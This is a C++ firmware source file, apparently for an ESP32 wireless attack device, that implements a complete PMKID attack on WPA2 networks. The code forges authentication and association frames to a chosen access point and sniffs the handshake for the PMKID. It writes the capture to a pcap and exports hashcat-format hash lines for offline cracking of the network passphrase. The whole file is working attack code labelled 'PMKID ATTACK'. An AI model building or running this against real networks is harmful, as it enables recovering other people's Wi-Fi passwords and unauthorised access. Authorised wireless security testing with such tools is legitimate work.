#include "pmkid.h"
#include "pcap_writer.h"
#include "tx_count.h"
#include "radio_manager.h"
#include "attack_engine.h"
#include "attack_control.h"
#include "state_machine.h"
#include "ui_helpers.h"
#include "recon.h"
#include <LittleFS.h>
#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/portmacro.h"

bool isPmkidRunning = false;
unsigned long pmkidStartTime = 0;
volatile int pmkidM1 = 0;
volatile int pmkidM2 = 0;
volatile int pmkidM3 = 0;
volatile int pmkidM4 = 0;
volatile int pmkidFull = 0;
volatile int pmkidPacketCount = 0;
volatile int pmkidFoundCount = 0;
volatile int pmkidAssocSent = 0;
PmkidEntry g_pmkidEntries[PMKID_MAX];

static uint8_t g_pmkidClientMac[6] = {0};
static bool g_pmkidSawM1 = false;
static bool g_pmkidSawM2 = false;
static bool g_pmkidSawM3 = false;
static bool g_pmkidSawM4 = false;
static volatile bool g_pmkidNewFound = false;
static unsigned long g_pmkidLastAssoc = 0;
static portMUX_TYPE g_pmkidMux = portMUX_INITIALIZER_UNLOCKED;
static PcapWriter g_pmkidPcap;

static String hexStr(const uint8_t* b, int n, bool upper) {
  String s;
  s.reserve(n * 2);
  const char* fmt = upper ? "%02X" : "%02x";
  char tmp[3];
  for (int i = 0; i < n; i++) {
    snprintf(tmp, sizeof(tmp), fmt, b[i]);
    s += tmp;
  }
  return s;
}

static String jsonEscape(const String& in) {
  String out;
  out.reserve(in.length() + 8);
  for (unsigned int i = 0; i < in.length(); i++) {
    char c = in.charAt(i);
    if (c == '"' || c == '\\') { out += '\\'; out += c; }
    else if (c == '\n') out += "\\n";
    else if (c == '\r') out += "\\r";
    else if (c == '\t') out += "\\t";
    else out += c;
  }
  return out;
}

static void pmkidAdd(const uint8_t* apMac, const uint8_t* clientMac, const uint8_t* pmkid) {
  for (int i = 0; i < PMKID_MAX; i++) {
    if (g_pmkidEntries[i].valid &&
        memcmp(g_pmkidEntries[i].apMac, apMac, 6) == 0 &&
        memcmp(g_pmkidEntries[i].pmkid, pmkid, 16) == 0) {
      return; // sudah ada
    }
  }
  for (int i = 0; i < PMKID_MAX; i++) {
    if (!g_pmkidEntries[i].valid) {
      memcpy(g_pmkidEntries[i].apMac, apMac, 6);
      memcpy(g_pmkidEntries[i].clientMac, clientMac, 6);
      memcpy(g_pmkidEntries[i].pmkid, pmkid, 16);
      strncpy(g_pmkidEntries[i].ssid, targetSSID.c_str(), 32);
      g_pmkidEntries[i].ssid[32] = 0;
      g_pmkidEntries[i].channel = g_targetChannel;
      g_pmkidEntries[i].valid = true;
      pmkidFoundCount++;
      g_pmkidNewFound = true;
      break;
    }
  }
}

// Bangun Authentication Request open-system sebelum Association Request.
static int buildAuthRequest(uint8_t* frame, const uint8_t* bssid,
                            const uint8_t* clientMac) {
  memset(frame, 0, 30);
  int p = 0;
  frame[p++] = 0xB0; frame[p++] = 0x00;            // FC: Authentication
  frame[p++] = 0x00; frame[p++] = 0x00;            // duration
  memcpy(&frame[p], bssid, 6);      p += 6;        // DA = AP
  memcpy(&frame[p], clientMac, 6);  p += 6;        // SA = client
  memcpy(&frame[p], bssid, 6);      p += 6;        // BSSID = AP
  frame[p++] = 0x00; frame[p++] = 0x00;            // sequence control
  frame[p++] = 0x00; frame[p++] = 0x00;            // auth algorithm: open system
  frame[p++] = 0x01; frame[p++] = 0x00;            // auth sequence: 1
  frame[p++] = 0x00; frame[p++] = 0x00;            // status: success
  return p;
}
// Bangun Association Request (802.11) dengan RSN IE WPA2-PSK.
static int buildAssocRequest(uint8_t* frame, const uint8_t* bssid,
                             const uint8_t* clientMac, const char* ssid) {
  int ssidLen = strlen(ssid);
  if (ssidLen > 32) ssidLen = 32;

  memset(frame, 0, 128);
  int p = 0;
  frame[p++] = 0x00; frame[p++] = 0x00;            // FC: Association Request
  frame[p++] = 0x00; frame[p++] = 0x00;            // duration
  memcpy(&frame[p], bssid, 6);      p += 6;        // DA = AP
  memcpy(&frame[p], clientMac, 6);  p += 6;        // SA = client
  memcpy(&frame[p], bssid, 6);      p += 6;        // BSSID = AP
  frame[p++] = 0x00; frame[p++] = 0x00;            // sequence control
  frame[p++] = 0x11; frame[p++] = 0x04;            // capability: ESS+Privacy+Short Slot
  frame[p++] = 0x0A; frame[p++] = 0x00;            // listen interval

  frame[p++] = 0x00;                               // SSID IE
  frame[p++] = (uint8_t)ssidLen;
  memcpy(&frame[p], ssid, ssidLen); p += ssidLen;

  static const uint8_t rates[8] = {0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};
  frame[p++] = 0x01; frame[p++] = 0x08;            // Supported Rates IE
  memcpy(&frame[p], rates, 8); p += 8;

  frame[p++] = 0x30; frame[p++] = 0x14;            // RSN IE, length 20
  frame[p++] = 0x01; frame[p++] = 0x00;            // version
  frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = 0x04; // group CCMP
  frame[p++] = 0x01; frame[p++] = 0x00;            // pairwise count 1
  frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = 0x04; // pairwise CCMP
  frame[p++] = 0x01; frame[p++] = 0x00;            // akm count 1
  frame[p++] = 0x00; frame[p++] = 0x0F; frame[p++] = 0xAC; frame[p++] = 0x02; // AKM PSK (0x000FAC02)
  frame[p++] = 0x00; frame[p++] = 0x00;            // RSN capabilities
  return p;
}

// Parse EAPOL-Key M1 (dari AP) untuk ambil PMKID dari RSN IE di Key Data.
static void pmkidParseM1(const uint8_t* p, uint16_t sigLen, int eapolPos,
                         const uint8_t* clientMac) {
  if (eapolPos + 4 + 95 > sigLen) return;

  uint8_t desc = p[eapolPos + 4];
  if (desc != 0x02) return; // harus RSN (WPA2)

  uint16_t keyInfo = (uint16_t)p[eapolPos + 4 + 1] | ((uint16_t)p[eapolPos + 4 + 2] << 8);
  if ((keyInfo & 0x0007) != 0x0002) return; // descriptor version 2
  if (keyInfo & 0x0008) return;             // pairwise (bukan group)
  if (!(keyInfo & 0x0080)) return;          // key ACK (M1/M3)
  if (keyInfo & 0x0100) return;             // tanpa MIC -> M1

  // EAPOL-Key 'Key Data Length' adalah big-endian (ff01: 00 1C = 28).
  uint16_t kdLen = ((uint16_t)p[eapolPos + 4 + 93] << 8) | (uint16_t)p[eapolPos + 4 + 94];
  if (kdLen == 0) return;
  if (eapolPos + 4 + 95 + kdLen > sigLen) kdLen = sigLen - (eapolPos + 4 + 95);
  const uint8_t* kd = &p[eapolPos + 4 + 95];

  int off = 0;
  while (off + 2 <= kdLen) {
    uint8_t eid = kd[off];
    uint8_t elen = kd[off + 1];
    if (off + 2 + elen > kdLen) break;

    if (eid == 0x30) { // RSN IE
      int r = off + 2;
      int end = off + 2 + elen;
      int pos = r + 2 + 4;             // version(2) + group(4)
      if (pos + 2 <= end) {
        int pwCnt = kd[pos] | (kd[pos + 1] << 8);
        pos += 2 + pwCnt * 4;
        if (pos + 2 <= end) {
          int akmCnt = kd[pos] | (kd[pos + 1] << 8);
          pos += 2 + akmCnt * 4;
          if (pos + 2 <= end) {
            pos += 2; // RSN capabilities
            if (pos + 2 <= end) {
              int pmkidCnt = kd[pos] | (kd[pos + 1] << 8);
              pos += 2;
              for (int i = 0; i < pmkidCnt; i++) {
                if (pos + 16 > end) break;
                pmkidAdd(&p[10], clientMac, &kd[pos]);
                pos += 16;
              }
            }
          }
        }
      }
    }
    off += 2 + elen;
  }
}

static void pmkidCaptureCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!isPmkidRunning) return;

  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* p = pkt->payload;
  uint16_t sigLen = pkt->rx_ctrl.sig_len;

  if (type == WIFI_PKT_MGMT) {
    // Simpan beacon target agar SSID/AP tersedia di file pcap.
    if (sigLen >= 24 && ((p[0] >> 4) & 0x0F) == 0x08 && memcmp(&p[10], g_targetBSSID, 6) == 0) {
      g_pmkidPcap.writeFrame(p, sigLen, pkt->rx_ctrl.rssi, pkt->rx_ctrl.channel);
    }
    return;
  }

  if (type != WIFI_PKT_DATA || sigLen < 32) return;

  int eapolPos = -1;
  for (int hl = 24; hl <= 26 && hl + 8 <= sigLen; hl += 2) {
    if (p[hl] == 0xAA && p[hl + 1] == 0xAA && p[hl + 2] == 0x03 && p[hl + 3] == 0x00 &&
        p[hl + 4] == 0x00 && p[hl + 5] == 0x00 && p[hl + 6] == 0x88 && p[hl + 7] == 0x8E) {
      eapolPos = hl + 8;
      break;
    }
  }
  if (eapolPos < 0 || eapolPos + 4 > sigLen) return;
  if (p[eapolPos + 1] != 3) return; // EAPOL-Key saja

  bool fromAP = (memcmp(&p[10], g_targetBSSID, 6) == 0);
  bool toAP   = (memcmp(&p[4],  g_targetBSSID, 6) == 0);

  g_pmkidPcap.writeFrame(p, sigLen, pkt->rx_ctrl.rssi, pkt->rx_ctrl.channel);

  portENTER_CRITICAL(&g_pmkidMux);
  pmkidPacketCount++;
  if (fromAP && !g_pmkidSawM1) { g_pmkidSawM1 = true; pmkidM1++; }
  else if (toAP && g_pmkidSawM1 && !g_pmkidSawM2) { g_pmkidSawM2 = true; pmkidM2++; }
  else if (fromAP && g_pmkidSawM1 && g_pmkidSawM2 && !g_pmkidSawM3) { g_pmkidSawM3 = true; pmkidM3++; }
  else if (toAP && g_pmkidSawM1 && g_pmkidSawM2 && g_pmkidSawM3 && !g_pmkidSawM4) {
    g_pmkidSawM4 = true; pmkidM4++; pmkidFull++;
  }
  portEXIT_CRITICAL(&g_pmkidMux);

  if (fromAP) pmkidParseM1(p, sigLen, eapolPos, g_pmkidClientMac);
}

void startPmkidCapture() {
  if (targetSSID.length() == 0) {
#if NISKALA_HAS_TFT
    tft.fillScreen(TFT_BLACK);
    drawHeader("PMKID ATTACK", TFT_ORANGE);
    tft.setTextFont(2);
    tft.setTextColor(TFT_RED, TFT_BLACK);
    tft.setCursor(10, 40); tft.println("Target not selected.");
    tft.setCursor(10, 60); tft.println("Select an AP first");
    tft.setCursor(10, 80); tft.println("menu PMKID ATTACK.");
    delay(300);
#endif
    currentState = MAIN_MENU;
    drawMainMenu();
    return;
  }

  radioSetMode(RADIO_AP_STA);
  WiFi.softAP("NISKALA_PMKID", "12345678", g_targetChannel, 1);
  delay(400);
  esp_wifi_set_channel(g_targetChannel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_get_mac(WIFI_IF_STA, g_pmkidClientMac);
  esp_wifi_set_promiscuous_rx_cb(pmkidCaptureCb);

  pmkidM1 = pmkidM2 = pmkidM3 = pmkidM4 = pmkidFull = pmkidPacketCount = 0;
  pmkidFoundCount = 0;
  pmkidAssocSent = 0;
  g_pmkidSawM1 = g_pmkidSawM2 = g_pmkidSawM3 = g_pmkidSawM4 = false;
  g_pmkidNewFound = false;
  g_pmkidLastAssoc = 0;
  for (int i = 0; i < PMKID_MAX; i++) g_pmkidEntries[i].valid = false;

  pmkidStartTime = millis();
  isPmkidRunning = true;
  applyPromiscuousFilter(false);
  radioSetPromiscuous(true, g_targetChannel);

  g_pmkidPcap.setMaxBytes(250000);
  g_pmkidPcap.begin("/pmkid_capture.pcap");

  drawPmkidCapture(0);
  Serial.printf("[PMKID] Capture start %s ch=%d client=%s\n",
                targetSSID.c_str(), g_targetChannel, hexStr(g_pmkidClientMac, 6, true).c_str());
}

void stopPmkidCapture() {
  isPmkidRunning = false;
  esp_wifi_set_promiscuous(false);
  radioSetMode(RADIO_STA);
  g_pmkidPcap.close();
  pmkidExportToFile("/pmkid.16800", "/pmkid.22000");
  Serial.println("[PMKID] Capture stop");
  Serial.printf("[PMKID] PMKID=%d assoc=%d pcap=%u bytes\n",
                pmkidFoundCount, pmkidAssocSent, (unsigned)g_pmkidPcap.bytesWritten());
  if (pmkidFoundCount > 0) {
    Serial.println(buildPmkidHashcat16800());
    Serial.println(buildPmkidHashcat22000());
  }
}

void pmkidCaptureTick() {
  if (!isPmkidRunning) return;
  unsigned long now = millis();

  if (now - g_pmkidLastAssoc > 2000) {
    g_pmkidLastAssoc = now;
    uint8_t frame[128];
    int authLen = buildAuthRequest(frame, g_targetBSSID, g_pmkidClientMac);
    sendWifiFrameAndCount(frame, authLen, true);
    int len = buildAssocRequest(frame, g_targetBSSID, g_pmkidClientMac, targetSSID.c_str());
    sendWifiFrameAndCount(frame, len, true);
    pmkidAssocSent++;
  }

  if (g_pmkidNewFound) {
    g_pmkidNewFound = false;
    Serial.printf("[PMKID] Found %d PMKID(s)\n", pmkidFoundCount);
  }

  static unsigned long lastDraw = 0;
  if (now - lastDraw > 500) {
    lastDraw = now;
    drawPmkidCapture(0);
    g_pmkidPcap.flush();
  }
}

#if NISKALA_HAS_TFT
void drawPmkidCapture(int frame) {
  (void)frame;
  tft.fillScreen(TFT_BLACK);
  drawHeader("PMKID ATTACK", TFT_ORANGE);
  tft.setTextFont(1);
  tft.setTextColor(TFT_CYAN, TFT_BLACK);
  tft.setCursor(4, 28);
  tft.print(targetSSID.substring(0, 18));
  tft.print(" ch="); tft.print(g_targetChannel);

  tft.setTextColor(TFT_WHITE, TFT_BLACK);
  tft.setCursor(4, 44);
  tft.print("M1:"); tft.print(pmkidM1);
  tft.print(" M2:"); tft.print(pmkidM2);
  tft.print(" M3:"); tft.print(pmkidM3);
  tft.print(" M4:"); tft.print(pmkidM4);

  tft.setTextColor(TFT_GREEN, TFT_BLACK);
  tft.setCursor(4, 66);
  tft.printf("PMKID:%d  FULL:%d", pmkidFoundCount, pmkidFull);

  tft.setTextColor(TFT_YELLOW, TFT_BLACK);
  tft.setCursor(4, 82);
  tft.printf("EAPOL:%d  ASSOC:%d", pmkidPacketCount, pmkidAssocSent);

  unsigned long elapsed = (millis() - pmkidStartTime) / 1000;
  tft.setTextColor(TFT_YELLOW, TFT_BLACK);
  tft.setCursor(4, 102);
  tft.print("TIME:"); tft.print(elapsed); tft.print("s");

  drawFooter("TOMBOL = STOP");
}
#else
void drawPmkidCapture(int) {}
#endif

String buildPmkidJson() {
  String j = "{\"running\":" + String(isPmkidRunning ? "true" : "false");
  j += ",\"target\":\"" + jsonEscape(targetSSID) + "\"";
  j += ",\"channel\":" + String(g_targetChannel);
  j += ",\"m1\":" + String(pmkidM1);
  j += ",\"m2\":" + String(pmkidM2);
  j += ",\"m3\":" + String(pmkidM3);
  j += ",\"m4\":" + String(pmkidM4);
  j += ",\"full\":" + String(pmkidFull);
  j += ",\"packets\":" + String(pmkidPacketCount);
  j += ",\"assoc_sent\":" + String(pmkidAssocSent);
  j += ",\"pmkid_found\":" + String(pmkidFoundCount);
  j += ",\"pcap_bytes\":" + String(g_pmkidPcap.bytesWritten());
  j += ",\"entries\":[";
  bool first = true;
  for (int i = 0; i < PMKID_MAX; i++) {
    if (!g_pmkidEntries[i].valid) continue;
    if (!first) j += ",";
    first = false;
    j += "{\"ap\":\"" + hexStr(g_pmkidEntries[i].apMac, 6, true) + "\"";
    j += ",\"client\":\"" + hexStr(g_pmkidEntries[i].clientMac, 6, true) + "\"";
    j += ",\"pmkid\":\"" + hexStr(g_pmkidEntries[i].pmkid, 16, true) + "\"";
    j += ",\"ssid\":\"" + jsonEscape(String(g_pmkidEntries[i].ssid)) + "\"";
    j += ",\"channel\":" + String(g_pmkidEntries[i].channel);
    j += "}";
  }
  j += "]}";
  return j;
}

String buildPmkidHashcat16800() {
  String s;
  for (int i = 0; i < PMKID_MAX; i++) {
    if (!g_pmkidEntries[i].valid) continue;
    int sl = strlen(g_pmkidEntries[i].ssid);
    s += hexStr(g_pmkidEntries[i].pmkid, 16, true) + "*" +
         hexStr(g_pmkidEntries[i].apMac, 6, true) + "*" +
         hexStr(g_pmkidEntries[i].clientMac, 6, true) + "*" +
         hexStr((const uint8_t*)g_pmkidEntries[i].ssid, sl, true) + "\n";
  }
  return s;
}

String buildPmkidHashcat22000() {
  String s;
  for (int i = 0; i < PMKID_MAX; i++) {
    if (!g_pmkidEntries[i].valid) continue;
    int sl = strlen(g_pmkidEntries[i].ssid);
    s += "WPA*01*" +
         hexStr(g_pmkidEntries[i].pmkid, 16, false) + "*" +
         hexStr(g_pmkidEntries[i].apMac, 6, false) + "*" +
         hexStr(g_pmkidEntries[i].clientMac, 6, false) + "*" +
         hexStr((const uint8_t*)g_pmkidEntries[i].ssid, sl, false) + "***\n";
  }
  return s;
}

bool pmkidExportToFile(const char* path16800, const char* path22000) {
  if (!LittleFS.begin(true)) return false;
  fs::File f = LittleFS.open(path16800, "w");
  if (!f) return false;
  f.print(buildPmkidHashcat16800());
  f.close();

  f = LittleFS.open(path22000, "w");
  if (!f) return false;
  f.print(buildPmkidHashcat22000());
  f.close();
  return true;
}
